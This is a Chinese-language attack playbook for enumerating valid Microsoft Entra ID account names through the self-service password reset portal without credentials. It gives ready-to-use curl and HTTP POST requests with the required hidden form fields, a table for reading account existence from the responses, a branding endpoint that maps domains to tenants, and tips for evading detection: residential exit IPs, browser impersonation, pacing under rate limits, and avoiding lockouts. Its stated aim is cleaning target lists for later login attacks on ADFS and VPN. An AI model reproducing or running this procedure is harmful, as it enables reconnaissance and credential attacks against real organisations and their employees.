# Microsoft Entra SSPR 门户用户名步骤：零凭据 UPN 存在性枚举

## 0. 适用条件与前置

- 目标组织使用 **Microsoft Entra ID（Azure AD）**，其已验证域（`<CORP>.<tld>`）下存在员工账号。
- `passwordreset.microsoftonline.com`（Entra 自助密码重置门户，ASP.NET WebForms）匿名可达；**无需任何凭据、Cookie、验证码**。
- 全程必须保持同一会话：Cookie（`SessionId` / `TrackingId` / `flt`）+ 表单隐藏域
  `__VIEWSTATE`、`__EVENTVALIDATION`、`ctl00$ContentPlaceholderMainContent$WorkflowConsistencyCheck`、
  `ctl00$CorrelationID`。**每次 POST 后令牌失效，下一次必须重新 GET 取新值。**
- 出口建议目标国住宅 IP，客户端用 `curl_cffi` `impersonate=chrome131`；有系统代理时
  `trust_env=False` / `curl --noproxy '*'`，否则代理页会造成假响应。

## 1. 取会话与一次性令牌

```bash
curl -sS -c cj -A '<chrome UA>' https://passwordreset.microsoftonline.com/ -o step1.html
# 从 step1.html 提取：
#   __VIEWSTATE
#   __EVENTVALIDATION
#   ctl00$ContentPlaceholderMainContent$WorkflowConsistencyCheck
#   ctl00$CorrelationID
#   ctl00$ContentPlaceholderMainContent$CurrentViewName   (= ViewUserIdentifierVerification)
```

## 2. 提交候选用户名

```http
POST / HTTP/1.1
Host: passwordreset.microsoftonline.com
Content-Type: application/x-www-form-urlencoded
Cookie: SessionId=...; TrackingId=...; flt=...

__EVENTTARGET=ctl00%24ContentPlaceholderMainContent%24ButtonNext
&__EVENTARGUMENT=
&__LASTFOCUS=
&__VIEWSTATE=<step1>
&__EVENTVALIDATION=<step1>
&ctl00%24ContentPlaceholderMainContent%24TextBoxUserIdentifier=<user>%40<CORP>.<tld>
&ctl00%24ContentPlaceholderMainContent%24CurrentViewName=ViewUserIdentifierVerification
&ctl00%24ContentPlaceholderMainContent%24WorkflowConsistencyCheck=<step1>
&ctl00%24CorrelationID=<step1>
&ctl00%24OrgIdUserName=
&ctl00%24OrgIdTenantDomain=
&ctl00%24NameCoexistenceAccount=
```

## 3. 判据（响应 200）

| 观测 | 结论 |
|---|---|
| `CurrentViewName=ViewFederatedUser`，文案「因组织未启用密码写回，无法自行重置密码」 | **账号存在**（且该租户未启用 password writeback） |
| `CurrentViewName=ViewUserIdentifierVerification` + `UserIdErrorLabel` = 「指定邮箱/用户名不存在或不适配自助重置」 | 账号不存在 / 不适配 SSPR |
| 提示「Microsoft 账号与个人邮箱在此不可用」 | 个人 MSA（outlook.com/hotmail 等），不是企业 UPN |
| 回到起始视图 / 视图状态错误 / 200 但无任何 ViewName 变化 | 令牌过期或被复用，**重新 GET** 后再判 |

> **关键校准**：`ViewFederatedUser` 是「账号真实存在 + 租户未启用 password writeback」的组合信号。
> 若租户启用了写回，真实账号会进入验证方式选择等其它视图。批量前**必须先用一个已知真实 UPN
> 跑出基线**，确认本租户的「存在」视图长什么样；否则会把真实账号误判为不存在（假阴性）。
> 该通道与 `ROPC 50034/50126`（kb id=532）互补：不触发智能锁定/50053，适合作为**低噪**的存在性
> 校验或名单清洗通道。

## 4. 顺带：域级租户品牌泄露

```http
POST /Default.aspx/GetBrandingInfo HTTP/1.1
Host: passwordreset.microsoftonline.com
Content-Type: application/json

{"tenantDomain":"","userName":"<任意>@<CORP>.<tld>","isLocalAccount":false}
```

返回 `{"d":"{\"TenantBrandName\": \"<品牌>\", \"BannerLogoUrl\": \"https://aadcdn.msauthimages.net/...\"}"}`；
非该租户已验证域返回 `null`。可用于确认某域名是否属于同一 Entra 租户。

## 5. 失败时的常见原因

- **没有走同一会话 / 复用旧 `__VIEWSTATE`**：返回通用错误页，极易被误读成「账号不存在」。每次 POST 前重新 GET。
- **隐藏域漏传**：`WorkflowConsistencyCheck`、`CorrelationID`、`CurrentViewName` 缺一即失败。
- **本租户启用了 password writeback**：真实账号不会停在 `ViewFederatedUser`，需按第 3 节基线重新定判据。
- **目标域不在该租户**：直接回通用错误；用第 4 节 `GetBrandingInfo` 反查域归属。
- **代理污染**：本机代理必须 `--noproxy '*'` / `trust_env=False`，否则拿到的不是门户响应。
- **频控**：本类门户对低频枚举较宽松（实测 10+ 次无 CAPTCHA/限速），但仍应串行、每 UPN 仅 1 次、间隔 ≥2.5s。

## 6. 结论口径

这是**用户存在性/租户配置泄露**，不是口令 oracle：SSPR 用户名步骤不校验口令。价值在于
零凭据、低噪地验证 UPN 是否为真实登录名（供后续针对 ADFS/VPN/其它入口的定向尝试做名单清洗），
并顺带判定租户未启用 password writeback（云端 SSPR 对联邦用户不可用）。